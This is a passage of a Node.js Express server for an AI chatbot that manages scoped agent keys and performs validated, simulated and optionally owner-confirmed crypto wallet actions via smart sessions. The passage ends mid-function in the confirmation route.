require('dotenv').config();
const { assertStartupEnv, createRequestRateLimit, createUserRateLimit } = require('./httpLimits');
try {
    assertStartupEnv();
} catch (error) {
    process.exit(1);
}
process.on('unhandledRejection', (reason) => {
    console.error('[process] Unhandled promise rejection:', reason instanceof Error ? reason.stack || reason.message : reason);
});
process.on('uncaughtException', (error) => {
    console.error('[process] Uncaught exception, exiting:', error.stack || error.message);
    process.exit(1);
});
const express = require('express');
const cors = require('cors');
const axios = require('axios');
const { ethers } = require('ethers');
const { Groq } = require('groq-sdk');
const {
    encodeERC7579Single,
    encodeERC7579Batch,
    encodeUniswapSwap,
    encodeERC20Transfer,
    buildAndSendAgentOp,
    waitForUserOp
} = require('./userOpBuilder');
const { planGas, publicGasPlan, gasNoteFor } = require('./paymasterRouter');
const { toPublicError } = require('./errorTranslator');
const { ActionTag } = require('@aa/action-tags');
const smartSessions = require('@aa/smart-sessions');
const { getStubSignature } = require('./stubSignature');
const {
    MAX_MESSAGE_CHARS,
    createProviderCache,
    minOutAfterSlippage,
    parsePositiveAmount,
    parseRecipient,
    requireGrantedRecipient
} = require('./chatSafety');
const { createAuthMiddleware, getAuthorization } = require('../packages/server-auth');

const { loadChains } = require('./chains');
const { describeIntent, simulateExecution, decideTier, publicPreview } = require('./agentPipeline');
const { SYSTEM_PROMPT, toolsFor } = require('./agentPrompt');
const { validateToolCalls } = require('./toolValidation');
const { createFinancialRouter, startProposalSweeper } = require('./financial/routes');
const { createStore, createLock, createIdempotency, LockBusyError } = require('./kvStore');
const { createChatHistory } = require('./chatHistory');
const { looksLikeAction, groupMembers, unionTools, memberForTool, conversationKey } = require('./assistantGroup');
const { createPendingActions } = require('./pendingActions');

const chainRegistry = loadChains();
if (chainRegistry.enabledChainIds.length === 0) {
    console.error('ENABLED_CHAIN_IDS is empty: set it in chatbot-server/.env (for example 84532 for Base Sepolia).');
    process.exit(1);
}
const TOOL_ACTION_TAGS = Object.freeze({
    uniswap_swap: [ActionTag.SWAP],
    erc20_transfer: [ActionTag.ERC20_TRANSFER],
    aave_supply: [ActionTag.AAVE_SUPPLY],
    transfer_eth: [ActionTag.ETH_TRANSFER]
});

const app = express();
app.disable('x-powered-by');
if (process.env.TRUST_PROXY) app.set('trust proxy', /^\d+$/.test(process.env.TRUST_PROXY) ? Number(process.env.TRUST_PROXY) : process.env.TRUST_PROXY === 'true');
const parseCorsOrigins = () => {
    const raw = process.env.CHATBOT_CORS_ORIGINS || process.env.CORS_ORIGINS || '';
    const origins = raw.split(',').map((origin) => origin.trim()).filter(Boolean);
    if (origins.length > 0) return origins;
    // Never default to "any origin" in production; local development keeps working with the Vite dev server.
    if (process.env.NODE_ENV === 'production') {
        console.warn('CHATBOT_CORS_ORIGINS is not set: cross-origin browser requests are refused.');
        return false;
    }
    return ['http://localhost:5173', 'http://127.0.0.1:5173'];
};

app.use(cors({
    origin: parseCorsOrigins(),
    methods: ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS'],
    allowedHeaders: ['Content-Type', 'Authorization', 'Idempotency-Key']
}));
app.options('/{*splat}', cors());
app.use(express.json({ limit: process.env.JSON_BODY_LIMIT || '1mb' }));
// Shared state: Redis when REDIS_URL is set (several replicas, restarts), memory otherwise (production requires Redis).
const kv = createStore();
// Per-client limit shared across replicas (RATE_LIMIT_MAX per RATE_LIMIT_WINDOW_MS, default 120/min; 0 turns it off).
const rateLimiter = createRequestRateLimit(kv);
if (rateLimiter) app.use(rateLimiter);

// Financial GET routes carry the chain in the path (/financial/portfolio/:chainId/...).
const chainIdFromPath = (req) => req.path.match(/^\/financial\/(?:portfolio|aave)\/(\d+)(?:\/|$)/)?.[1];
app.use('/api', (req, res, next) => {
    const requestedChainId = Number(req.query.chainId || req.body?.chainId || chainIdFromPath(req) || chainRegistry.defaultChainId);
    if (!chainRegistry.isEnabled(requestedChainId)) {
        return res.status(400).json({
            code: 'WRONG_NETWORK',
            error: `This platform is available only on: ${chainRegistry.describe()}.`
        });
    }
    next();
});

// Bounded model calls: a hung LLM request must not hold the HTTP request (and the account lock) forever.
const groq = new Groq({ apiKey: process.env.GROQ_API_KEY, timeout: Number(process.env.GROQ_TIMEOUT_MS || 30000), maxRetries: 1 });
const providerFor = createProviderCache();
const withAccountLock = createLock(kv, { ttlMs: 30_000, waitMs: Number(process.env.ACCOUNT_LOCK_WAIT_MS || 15_000) });
const idempotency = createIdempotency(kv);
// Conversation memory (1h idle / 8h cap). Context only: balances and policies always come from the backend.
const chatHistory = createChatHistory(kv);

/**
 * Idempotency-Key header (8-128 chars of [A-Za-z0-9_-]), scoped to the signed-in wallet and chain. Returns either a
 * stored/in-progress response to send as-is, or finish/abandon callbacks for this request.
 */
async function beginIdempotent(req, chainId) {
    const header = req.get('idempotency-key');
    const noop = { finish: async () => {}, abandon: async () => {} };
    if (typeof header !== 'string' || !/^[A-Za-z0-9_-]{8,128}$/.test(header)) return noop;
    const key = `${String(req.auth?.address).toLowerCase()}|${chainId}|${req.path}|${header}`;
    const state = await idempotency.begin(key);
    if (state.done) return { response: state.done };
    if (state.inProgress) return { response: { status: 409, body: { code: 'IN_PROGRESS', error: 'This request is already being processed.' } } };
    return { finish: (status, body) => idempotency.finish(key, status, body).catch(() => {}), abandon: () => idempotency.abandon(key).catch(() => {}) };
}
// Pending confirmations and the recipients each assistant has already paid (same shared store).
const pendingActions = createPendingActions(kv);
const agentStoreApiUrl = (process.env.AGENT_STORE_API_URL || process.env.CONFIG_API_URL || '').replace(/\/$/, '');
const defaultChainId = chainRegistry.defaultChainId;

app.use('/api', createAuthMiddleware({
    backendUrl: agentStoreApiUrl,
    defaultChainId,
    resolveChainId: chainIdFromPath,
    resolveAccount: (req) => req.body?.smartAccountAddress
        || req.path.match(/^\/agent\/(?:status\/|sync\/)?(0x[a-fA-F0-9]{40})(?:\/|$)/)?.[1]
        || req.path.match(/^\/chat\/history\/(0x[a-fA-F0-9]{40})(?:\/|$)/)?.[1]
        || req.path.match(/^\/financial\/portfolio\/\d+\/(0x[a-fA-F0-9]{40})(?:\/|$)/)?.[1]
        || req.path.match(/^\/financial\/aave\/\d+\/usdc\/(0x[a-fA-F0-9]{40})(?:\/|$)/)?.[1]
}));

const normalizeAddress = (value) => {
    if (!value || !ethers.isAddress(value)) return null;
    return value.toLowerCase();
};

const getAgentRuntimeStatus = (agent) => {
    if (agent.revoked || agent.status === 'revoked') return 'revoked';
    if (Number(agent.validUntil || 0) > 0 && Number(agent.validUntil) < Math.floor(Date.now() / 1000)) {
        return 'expired';
    }
    if (agent.status) return agent.status;
    return agent.authorized === false ? 'pending' : 'active';
};

const publicAgentConfig = (agent) => {
    const status = getAgentRuntimeStatus(agent);
    return {
        agentAddress: agent.agentAddress || agent.keyAddress,
        name: agent.name,
        groupId: agent.groupId || null,
        scope: agent.scope,
        maxAmount: agent.maxAmount,
        authorized: status === 'active',
        status,
        target: agent.target,
        selector: agent.selector,
        maxValueWei: agent.maxValueWei,
        validAfter: agent.validAfter,
        validUntil: agent.validUntil,
        revoked: status === 'revoked' || Boolean(agent.revoked),
        createdAt: agent.createdAt,
        authorizedAt: agent.authorizedAt || null,
        validatorType: agent.validatorType || 'smart-sessions',
        permissionId: agent.permissionId || null,
        enableCall: agent.enableCall || null,
        revokeCall: agent.revokeCall || null,
        budget: agent.budget || null,
        maxUses: agent.maxUses || null,
        spentUnits: agent.spentUnits || '0',
        usesCount: agent.usesCount || 0,
        recipients: agent.recipients || null
    };
};

const getRequestChainId = (req) => Number(req.query.chainId || req.body?.chainId || defaultChainId);

async function agentStoreRequest(method, path, data) {
    if (!agentStoreApiUrl || !getAuthorization()) throw new Error('Authenticated agent storage is unavailable.');
    const res = await axios({
        method,
        url: `${agentStoreApiUrl}${path}`,
        data,
        timeout: 8000,
        maxRedirects: 0,
        headers: {
            'Content-Type': 'application/json',
            Authorization: getAuthorization(),
            'X-Signing-Service-Token': process.env.SIGNING_SERVICE_TOKEN || ''
        }
    });
    return res.data;
}

/**
 * Reports an agent decision to the backend's decision log (best effort, never blocks the user). Prompts are sent only
 * as a SHA-256 hash; amounts and recipients come from the server-built preview, not from model text.
 */
function reportDecision({ chainId, smartAccountAddress, agentAddress, event, reason, callData, promptHash, details }) {
    const body = {
        chainId, event, actor: 'chatbot', reason: reason ? String(reason).slice(0, 300) : undefined,
        callDataHash: callData ? ethers.keccak256(callData) : undefined, promptHash, model: MODEL_ID, details
    };
    agentStoreRequest('post', `/agents/internal/${encodeURIComponent(smartAccountAddress)}/${encodeURIComponent(agentAddress)}/decisions`, body)
        .catch(() => console.warn('[Audit] decision report failed'));
}
const hashPrompt = (...parts) => '0x' + require('crypto').createHash('sha256').update(parts.join('\u0000')).digest('hex');
const MODEL_ID = process.env.GROQ_MODEL || 'openai/gpt-oss-120b';

/** The owner's (or the platform's) off-chain pause, checked before the model is even called. */
async function readPause(smartAccountAddress, chainId) {
    try {
        const status = await agentStoreRequest('get', `/agents/${encodeURIComponent(smartAccountAddress)}/pause?chainId=${Number(chainId)}`);
        if (status?.platform?.paused) return 'Assistants are paused for everyone right now.';
        if (status?.account?.paused) return 'Assistants are paused for this account. Resume them in the assistant settings.';
    } catch { /* the signing service enforces the switches anyway */ }
    return null;
}

async function listStoredAgents(smartAccountAddress, chainId) {
    const stored = await agentStoreRequest(
        'get',
        `/agents?smartAccount=${encodeURIComponent(smartAccountAddress)}&chainId=${encodeURIComponent(chainId)}`
    );
    if (!stored) return null;
    return stored;
}

async function getStoredAgent(smartAccountAddress, chainId, agentAddress) {
    return agentStoreRequest(
        'get',
        `/agents/internal/${encodeURIComponent(smartAccountAddress)}/${encodeURIComponent(agentAddress)}?chainId=${encodeURIComponent(chainId)}`
    );
}

app.get('/health', (req, res) => {
    res.json({
        status: 'ok',
        service: 'aa-smart-wallet-chatbot',
        timestamp: new Date().toISOString(),
        uptimeSeconds: Math.floor(process.uptime())
    });
});

app.post('/health', (req, res) => {
    res.send('OK');
});

// Generate an agent keypair for a smart account and set its scope
app.post('/api/agent/generate', async (req, res) => {
    try {
        const { smartAccountAddress, scope, maxAmount, name, groupId, validUntil, budget, maxUses, recipients } = req.body;
        const chainId = getRequestChainId(req);
        if (!smartAccountAddress || !scope) {
            return res.status(400).json({ error: 'Missing smartAccountAddress or scope' });
        }

        const accountKey = normalizeAddress(smartAccountAddress);
        if (!accountKey) {
            return res.status(400).json({ error: 'Invalid smartAccountAddress' });
        }

        const agentName = typeof name === 'string' && name.trim()
            ? name.trim().slice(0, 64)
            : undefined;
        const agent = await agentStoreRequest('post', '/agents', {
            smartAccountAddress, ownerEoa: req.auth.address, chainId,
            name: agentName, groupId: typeof groupId === 'string' && /^[A-Za-z0-9-]{8,64}$/.test(groupId) ? groupId : undefined,
            scope, maxAmount: maxAmount || '0',
            // Smart Sessions: the backend compiles these into the on-chain session
            validUntil, budget, maxUses, recipients
        });
        if (!agent) return res.status(503).json({ error: 'The signing service is unavailable.' });
        res.json(publicAgentConfig(agent));
    } catch (e) {
        console.error('[Agent] Request failed.');
        // Name problems are written for the owner by the backend: show them instead of a generic failure.
        const backendMessage = String(e?.response?.data?.message || e?.response?.data?.error || '');
        if ([400, 409].includes(e?.response?.status) && /^(You already have an assistant named|Assistant name must be|Too many assistants)/.test(backendMessage)) {
            return res.status(e.response.status).json({ code: 'INVALID_NAME', error: backendMessage.slice(0, 200) });
        }
        res.status(500).json(toPublicError(e, 'We could not create the assistant. Please try again.'));
    }
});

// Check agent status
app.get('/api/agent/status/:smartAccountAddress', async (req, res) => {
    if (!normalizeAddress(req.params.smartAccountAddress)) {
        return res.status(400).json({ error: 'Invalid smartAccountAddress' });
    }
    const chainId = getRequestChainId(req);
    let agents;
    try {
        agents = await listStoredAgents(req.params.smartAccountAddress, chainId);
    } catch (error) {
        return res.status(error.response?.status === 403 ? 403 : 503).json(toPublicError(error, 'We could not load the assistants.'));
    }
    if (!Array.isArray(agents)) {
        return res.status(400).json({ error: 'Invalid smartAccountAddress' });
    }

    if (agents.length === 0) {
        res.json({ configured: false });
    } else {
        const publicAgents = agents.map(publicAgentConfig);
        const firstAuthorized = publicAgents.find((agent) => agent.authorized) || publicAgents[0];
        res.json({
            configured: publicAgents.some((agent) => agent.authorized),
            agents: publicAgents,
            // Backward-compatible fields for older frontend code while Phase 3 UI migrates.
            agentAddress: firstAuthorized.agentAddress,
            scope: firstAuthorized.scope,
            maxAmount: firstAuthorized.maxAmount
        });
    }
});

app.patch('/api/agent/:smartAccountAddress/:agentAddress/authorize', async (req, res) => {
    const accountKey = normalizeAddress(req.params.smartAccountAddress);
    const agentKey = normalizeAddress(req.params.agentAddress);
    if (!accountKey || !agentKey) {
        return res.status(400).json({ error: 'Invalid smartAccountAddress or agentAddress' });
    }

    if (agentStoreApiUrl) {
        try {
            const agent = await agentStoreRequest(
                'patch',
                `/agents/${req.params.smartAccountAddress}/${req.params.agentAddress}/authorize`,
                {
                    chainId: getRequestChainId(req),
                    target: req.body.target,
                    selector: req.body.selector,
                    maxValueWei: req.body.maxValueWei,
                    validAfter: req.body.validAfter,
                    validUntil: req.body.validUntil,
                    txHashInstall: req.body.txHashInstall
                }
            );
            const agents = await listStoredAgents(req.params.smartAccountAddress, getRequestChainId(req));
            await clearAgentHistory(req, req.params.smartAccountAddress, req.params.agentAddress);
            return res.json({ agent, agents });
        } catch (error) {
            return res.status(error.response?.status || 500).json(toPublicError(error, 'We could not authorize the assistant.'));
        }
    }

    return res.status(503).json({ error: 'The signing service is unavailable.' });
});

app.patch('/api/agent/:smartAccountAddress/:agentAddress/revoke', async (req, res) => {
    const accountKey = normalizeAddress(req.params.smartAccountAddress);
    const agentKey = normalizeAddress(req.params.agentAddress);
    if (!accountKey || !agentKey) {
        return res.status(400).json({ error: 'Invalid smartAccountAddress or agentAddress' });
    }

    if (agentStoreApiUrl) {
        try {
            const agent = await agentStoreRequest(
                'patch',
                `/agents/${req.params.smartAccountAddress}/${req.params.agentAddress}/revoke`,
                {
                    chainId: getRequestChainId(req),
                    txHashRevoke: req.body.txHashRevoke
                }
            );
            const agents = await listStoredAgents(req.params.smartAccountAddress, getRequestChainId(req));
            await clearAgentHistory(req, req.params.smartAccountAddress, req.params.agentAddress);
            return res.json({ agent, agents });
        } catch (error) {
            return res.status(error.response?.status || 500).json(toPublicError(error, 'We could not revoke the assistant.'));
        }
    }

    return res.status(503).json({ error: 'The signing service is unavailable.' });
});

app.delete('/api/agent/:smartAccountAddress/:agentAddress', async (req, res) => {
    const accountKey = normalizeAddress(req.params.smartAccountAddress);
    const agentKey = normalizeAddress(req.params.agentAddress);
    if (!accountKey || !agentKey) {
        return res.status(400).json({ error: 'Invalid smartAccountAddress or agentAddress' });
    }

    if (agentStoreApiUrl) {
        try {
            const agent = await agentStoreRequest(
                'patch',
                `/agents/${req.params.smartAccountAddress}/${req.params.agentAddress}/revoke`,
                {
                    chainId: getRequestChainId(req),
                    txHashRevoke: req.query.txHashRevoke
                }
            );
            const agents = await listStoredAgents(req.params.smartAccountAddress, getRequestChainId(req));
            await clearAgentHistory(req, req.params.smartAccountAddress, req.params.agentAddress);
            return res.json({ removed: true, agent, agents });
        } catch (error) {
            return res.status(error.response?.status || 500).json(toPublicError(error, 'We could not remove the assistant.'));
        }
    }

    return res.status(503).json({ error: 'The signing service is unavailable.' });
});

app.delete('/api/agent/:smartAccountAddress', async (req, res) => {
    const accountKey = normalizeAddress(req.params.smartAccountAddress);
    if (!accountKey) {
        return res.status(400).json({ error: 'Invalid smartAccountAddress' });
    }

    if (agentStoreApiUrl) {
        try {
            const previousAgents = (await listStoredAgents(req.params.smartAccountAddress, getRequestChainId(req)).catch(() => [])) || [];
            const agents = await agentStoreRequest(
                'delete',
                `/agents/${encodeURIComponent(req.params.smartAccountAddress)}?chainId=${encodeURIComponent(getRequestChainId(req))}${txHashQuery(req.query.txHashRevoke)}`
            );
            for (const a of previousAgents) await clearAgentHistory(req, req.params.smartAccountAddress, a.agentAddress, a);
            return res.json({ removed: true, agents });
        } catch (error) {
            return res.status(error.response?.status || 500).json(toPublicError(error, 'We could not remove the assistants.'));
        }
    }

    return res.status(503).json({ error: 'The signing service is unavailable.' });
});

/** Only a 32-byte hash may be forwarded as txHashRevoke (it is placed in a backend URL). */
function txHashQuery(value) {
    if (typeof value !== 'string' || !/^0x[0-9a-fA-F]{64}$/.test(value)) return '';
    return `&txHashRevoke=${value}`;
}

app.post('/api/agent/sync/:smartAccountAddress', async (req, res) => {
    const accountKey = normalizeAddress(req.params.smartAccountAddress);
    if (!accountKey) {
        return res.status(400).json({ error: 'Invalid smartAccountAddress' });
    }

    const activeAgentAddresses = Array.isArray(req.body.activeAgentAddresses)
        ? req.body.activeAgentAddresses
        : [];
    const moduleInstalled = Boolean(req.body.moduleInstalled);

    if (agentStoreApiUrl) {
        try {
            const agents = await agentStoreRequest(
                'post',
                `/agents/${req.params.smartAccountAddress}/sync`,
                {
                    chainId: getRequestChainId(req),
                    moduleInstalled,
                    activeAgentAddresses
                }
            );
            return res.json({ agents });
        } catch (error) {
            return res.status(error.response?.status || 500).json(toPublicError(error, 'We could not synchronize assistants.'));
        }
    }

    return res.status(503).json({ error: 'The signing service is unavailable.' });
});

// Main chat execution
const chatLimiter = createUserRateLimit(kv, Number(process.env.CHAT_RATE_LIMIT_PER_MINUTE || 20));
app.post('/api/chat', async (req, res) => {
    const { message, smartAccountAddress, agentAddress, chainId } = req.body || {};
    if (typeof message !== 'string' || !message.trim() || !smartAccountAddress) {
        return res.status(400).json({ error: 'Missing message or smartAccountAddress' });
    }
    if (message.length > MAX_MESSAGE_CHARS) {
        return res.status(400).json({ error: `Messages are limited to ${MAX_MESSAGE_CHARS} characters.` });
    }
    if (!agentAddress) {
        return res.status(400).json({ error: 'Missing agentAddress' });
    }
    if (!normalizeAddress(smartAccountAddress) || !normalizeAddress(agentAddress)) {
        return res.status(400).json({ error: 'Invalid smartAccountAddress or agentAddress' });
    }
    // Each chat may call the model and send transactions: cap it per signed-in wallet, not only per IP.
    if (!(await chatLimiter(req.auth?.address || req.ip))) {
        return res.status(429).json({ code: 'RATE_LIMITED', error: 'Too many requests. Please wait a moment.' });
    }

    const requestedChainId = Number(chainId || defaultChainId);
    const localChain = chainRegistry.get(requestedChainId);
    if (!localChain) {
        return res.status(400).json({ code: 'WRONG_NETWORK', error: `Chain ${requestedChainId} is not enabled.` });
    }

    // Retried requests (double click, network blip) must not send the transaction twice.
    const idem = await beginIdempotent(req, requestedChainId);
    if (idem.response) return res.status(idem.response.status).json(idem.response.body);
    let recorded = false;
    const reply = async (status, body) => {
        recorded = true;
        await idem.finish(status, body);
        return res.status(status).json(body);
    };
    // Any response not sent through reply() (plain answers, validation errors, crashes) releases the key for a retry.
    res.on('close', () => { if (!recorded) idem.abandon(); });

    const loaded = await loadAgentContext({ requestedChainId, localChain, smartAccountAddress, agentAddress });
    if (loaded.error) return reply(loaded.error.status, loaded.error.body);
    const { activeChainInfo, bundlerUrl, chainProvider } = loaded;
    let config = loaded.config;
    // One conversation per assistant, shared by all of its permissions.
    const historyCtx = { owner: req.auth.address, chainId: requestedChainId, account: smartAccountAddress, agent: conversationKey(loaded.config) };
    const remember = (answer) => chatHistory.append(historyCtx, message, answer);

    // Questions (balances, earnings, advice) go to the financial assistant inside the same chat; requests to act stay here.
    if (!looksLikeAction(message)) {
        try {
            const fin = await axios.post(`http://127.0.0.1:${PORT}/api/financial/chat`,
                { message, smartAccountAddress, chainId: requestedChainId },
                { headers: { Authorization: req.get('authorization') }, timeout: Number(process.env.FINANCIAL_DELEGATE_TIMEOUT_MS || 45000) });
            const answer = typeof fin.data?.reply === 'string' && fin.data.reply ? fin.data.reply : 'I could not find an answer to that.';
            await remember(answer);
            return reply(200, { reply: answer, ops: [], source: 'financial', toolCalls: fin.data?.toolCalls || [],
                portfolio: fin.data?.portfolio, marketPrices: fin.data?.marketPrices, aaveMarket: fin.data?.aaveMarket });
        } catch (error) {
            console.error('[Chat] Financial assistant request failed.');
            return res.status(error.response?.status || 502).json(toPublicError(error, 'The assistant could not answer right now. Please try again.'));
        }
    }

    const pausedMessage = await readPause(smartAccountAddress, requestedChainId);
    if (pausedMessage) return res.status(403).json({ code: 'AGENTS_PAUSED', error: pausedMessage });
    const decision = (event, extra = {}) => reportDecision({ chainId: requestedChainId, smartAccountAddress, agentAddress: config.agentAddress, event, ...extra });
    // Every permission of this assistant that is currently usable.
    const siblings = config.groupId ? await listStoredAgents(smartAccountAddress, requestedChainId).catch(() => null) : null;
    const members = groupMembers(config, siblings || []);
    const memberTools = (member) => toolsFor(member, localChain);

    try {
        // 1. Setup tools based on scope
        // Transfer tools are offered only when the owner granted recipients (none = Aave-only USDC assistant).
        const tools = unionTools(members, memberTools);
        const systemPrompt = SYSTEM_PROMPT;

        // 2. Call the model (bounded by the client timeout set on the Groq client)
        const earlier = await chatHistory.promptMessages(historyCtx);
        const chatCompletion = await groq.chat.completions.create({
            messages: [
                { role: 'system', content: systemPrompt },
                ...earlier,
                { role: 'user', content: message }
            ],
            model: MODEL_ID,
            tools,
            tool_choice: 'auto'
        });

        const responseMessage = chatCompletion.choices?.[0]?.message;
        if (!responseMessage) return res.status(502).json({ code: 'MODEL_UNAVAILABLE', error: 'The assistant is unavailable. Please try again.' });
        if (!responseMessage.tool_calls || responseMessage.tool_calls.length === 0) {
            await remember(responseMessage.content);
            return res.json({ reply: responseMessage.content, ops: [] });
        }

        // 3. Validate what the model returned (untrusted input): one action, an allowed tool, well-formed arguments,
        // granted recipient, amount within the per-transaction limit, repeat 1-5.
        // Serve the action with the permission (member) that allows this tool; everything after runs exactly as for a single agent.
        const wantedTool = responseMessage.tool_calls[0]?.function?.name;
        const chosen = memberForTool(members, wantedTool, memberTools);
        if (chosen && String(chosen.agentAddress).toLowerCase() !== String(config.agentAddress).toLowerCase()) {
            const swapped = await loadAgentContext({ requestedChainId, localChain, smartAccountAddress, agentAddress: chosen.agentAddress });
            if (swapped.error) return reply(swapped.error.status, swapped.error.body);
            config = swapped.config;
        }
        const promptHash = hashPrompt(MODEL_ID, systemPrompt, message);
        const checked = validateToolCalls(responseMessage.tool_calls, config, smartAccountAddress);
        if (!checked.ok) {
            decision('REFUSED', { reason: checked.reason, promptHash, details: { tool: responseMessage.tool_calls.map((t) => t.function?.name).join(',').slice(0, 80) } });
            if (checked.code === 'ACTION_NOT_ALLOWED') return res.status(400).json({ code: 'ACTION_NOT_ALLOWED', error: 'This assistant is not authorized for that action.' });
            if (checked.code === 'ONE_ACTION') return res.json({ reply: 'I can do one action per message. Please ask for each action separately.', ops: [] });
            if (checked.code === 'BAD_ARGUMENTS') return res.json({ reply: 'I could not understand that request. Please rephrase it with the amount and recipient.', ops: [] });
            await remember(`Rejected: ${checked.reason}.`);
            return res.json({ reply: `Rejected: ${checked.reason}.`, ops: [] });
        }
        const toolCall = responseMessage.tool_calls[0];
        const { args, repeatCount } = checked;
        let callData;
        try {
            callData = await buildToolCallData(toolCall.function.name, args, {
                smartAccountAddress, localChain, activeChainInfo, config, provider: chainProvider
            });
        } catch (validationError) {
            decision('REFUSED', { reason: validationError.message, promptHash, details: { tool: toolCall.function.name } });
            return res.json({ reply: `Rejected: ${validationError.message}.`, ops: [] });
        }
        const toolName = toolCall.function.name;
        const operationTags = TOOL_ACTION_TAGS[toolName] || [ActionTag.FULL_SYNC];

        // 4. Describe (server-side), simulate, then run automatically or ask the user to confirm.
        const contracts = { usdc: localChain.usdcToken || activeChainInfo?.contracts?.usdcToken };
        let intent;
        try {
            intent = describeIntent(toolName, callData, { account: smartAccountAddress, usdc: contracts.usdc, repeat: repeatCount });
        } catch {
            return res.status(500).json({ code: 'INTENT_UNAVAILABLE', error: 'This action could not be prepared. Please try again.' });
        }
        const simulation = await simulateExecution({ provider: chainProvider, account: smartAccountAddress, callData,
            entryPoint: smartSessions.ADDRESSES.ENTRY_POINT_V07, expected: intent.expected, repeat: repeatCount });
        if (simulation.reverted || simulation.mismatches?.length) {
            decision('SIMULATION_FAILED', { reason: simulation.reason || 'balance changes did not match the request', callData, promptHash,
                details: { tool: toolName, mode: simulation.mode, summary: intent.text } });
        }
        if (simulation.reverted) {
            return reply(200, { reply: `I checked this first and it would fail: ${simulation.reason}. Nothing was sent.`, ops: [], preview: publicPreview(intent, simulation) });
        }
        if (simulation.mismatches?.length) {
            return reply(200, { reply: 'I checked this first and the balance changes did not match the request, so nothing was sent.', ops: [], preview: publicPreview(intent, simulation) });
        }
        const recipientsKey = `paid-recipients:${requestedChainId}:${smartAccountAddress.toLowerCase()}:${config.agentAddress.toLowerCase()}`;
        const knownRecipient = intent.recipient ? await kv.sismember(recipientsKey, intent.recipient.toLowerCase()) : true;
        const tier = decideTier({ intent, simulation, knownRecipient });
        const preview = publicPreview(intent, simulation);
        if (tier.requiresConfirmation) {
            const pending = await pendingActions.create({
                userAddress: String(req.auth.address).toLowerCase(), smartAccountAddress: smartAccountAddress.toLowerCase(), chainId: requestedChainId,
                agentAddress: config.agentAddress.toLowerCase(), toolName, callData, repeatCount, recipient: intent.recipient
            });
            decision('CONFIRM_REQUIRED', { reason: tier.reasons.join('; '), callData, promptHash,
                details: { tool: toolName, summary: intent.text, actionId: pending.id, simulation: simulation.mode } });
            await remember(`Asked the owner to confirm: ${intent.text}.`);
            // How gas will be paid, shown on the same card: paymaster enabled, or what to do to enable it.
            let gas = null;
            try {
                const nonce = await readAgentNonce(chainProvider, smartAccountAddress);
                gas = publicGasPlan(await planGasForAction({ requestedChainId, smartAccountAddress, config, chainProvider, callData, localChain, activeChainInfo, bundlerUrl, nonce }));
            } catch { console.warn('[Chat] Could not plan gas for the confirmation card.'); }
            return reply(200, {
                reply: `Please confirm: ${intent.text}. I need your approval because ${tier.reasons.join('; ')}.`,
                ops: [],
                pendingAction: { id: pending.id, expiresAt: new Date(pending.expiresAt).toISOString(), reasons: tier.reasons, gas, ...preview }
            });
        }
        const outcome = await executeAction({ requestedChainId, smartAccountAddress, config, chainProvider, callData, localChain, activeChainInfo, bundlerUrl, repeatCount, operationTags });
        if (outcome.status < 300 && intent.recipient) await kv.sadd(recipientsKey, intent.recipient.toLowerCase());
        decision('AUTO_EXECUTE', { reason: outcome.status < 300 ? 'within automatic-approval limits' : `failed with ${outcome.status}`, callData, promptHash,
            details: { tool: toolName, summary: intent.text, opHashes: (outcome.body?.ops || []).map((o) => o.opHash) } });
        await remember(outcome.status < 300 ? `Sent: ${intent.text}.` : 'The action could not be completed.');
        // Balances/limits changed (or may have): earlier answers must not be treated as current.
        await chatHistory.markStale(historyCtx);
        return reply(outcome.status, { ...outcome.body, preview });
    } catch (error) {
        console.error('[Chat] Request failed.');
        res.status(500).json(toPublicError(error));
    }
});

/** Drops the conversation of an assistant: its own key and, when it belongs to a group, the shared group key. */
async function clearAgentHistory(req, account, agentAddress, known) {
    const chainId = getRequestChainId(req);
    const stored = known || await getStoredAgent(account, chainId, String(agentAddress || '')).catch(() => null);
    const keys = new Set([agentAddress, conversationKey(stored || { agentAddress })]);
    for (const agent of keys) await chatHistory.clear({ owner: req.auth.address, chainId, account, agent });
}

// Rehydrate the chat after the browser cache/storage was cleared, or on another device.
app.get('/api/chat/history/:smartAccountAddress', async (req, res) => {
    if (!normalizeAddress(req.params.smartAccountAddress)) return res.status(400).json({ error: 'Invalid smartAccountAddress' });
    const stored = await getStoredAgent(req.params.smartAccountAddress, getRequestChainId(req), String(req.query.agentAddress || '')).catch(() => null);
    const turns = await chatHistory.list({ owner: req.auth.address, chainId: getRequestChainId(req), account: req.params.smartAccountAddress,
        agent: conversationKey(stored || { agentAddress: req.query.agentAddress }) });
    res.set('Cache-Control', 'no-store');
    return res.json({ turns });
});

// "New chat" / logout.
app.delete('/api/chat/history/:smartAccountAddress', async (req, res) => {
    if (!normalizeAddress(req.params.smartAccountAddress)) return res.status(400).json({ error: 'Invalid smartAccountAddress' });
    await clearAgentHistory(req, req.params.smartAccountAddress, req.query.agentAddress);
    return res.json({ cleared: true });
});

const PENDING_ERRORS = Object.freeze({
    NOT_FOUND: [404, 'This confirmation was not found. It may have been used already.'],
    EXPIRED: [410, 'This confirmation has expired. Ask the assistant again.'],
    FORBIDDEN: [403, 'This confirmation belongs to another wallet or account.']
});

/** Runs an action the user confirmed: the stored calldata, re-simulated against the current chain state. */
app.post('/api/chat/actions/:id/confirm', async (req, res) => {
    const { smartAccountAddress, chainId } = req.body || {};
    if (!normalizeAddress(smartAccountAddress)) return res.status(400).json({ error: 'Invalid smartAccountAddress' });
    if (!(await chatLimiter(req.auth?.address || req.ip))) return res.status(429).json({ code: 'RATE_LIMITED', error: 'Too many requests. Please wait a moment.' });
    const requestedChainId = Number(chainId || defaultChainId);
    const localChain = chainRegistry.get(requestedChainId);
    if (!localChain) return res.status(400).json({ code: 'WRONG_NETWORK', error: `Chain ${requestedChainId} is not enabled.` });
    // A retried confirm (network blip) returns the first result instead of "already used".
    const idem = await beginIdempotent(req, requestedChainId);
    if (idem.response) return res.status(idem.response.status).json(idem.response.body);
    const send = async (status, body) => { await idem.finish(status, body); return res.status(status).json(body); };
    const claimed = await pendingActions.claim(req.params.id, { userAddress: req.auth.address, smartAccountAddress, chainId: requestedChainId });
    if (claimed.error) {
        const [status, error] = PENDING_ERRORS[claimed.error];
        await idem.abandon();
        return res.status(status).json({ code: claimed.error, error });
    }
    const action = claimed.action;
    try {
        const loaded = await loadAgentContext({ requestedChainId, localChain, smartAccountAddress, agentAddress: action.agentAddress });
        if (loaded.error) return send(loaded.error.status, loaded.error.body);
        const { activeChainInfo, bundlerUrl, chainProvider, config } = loaded;
        const intent = describeIntent(action.toolName, action.callData, {
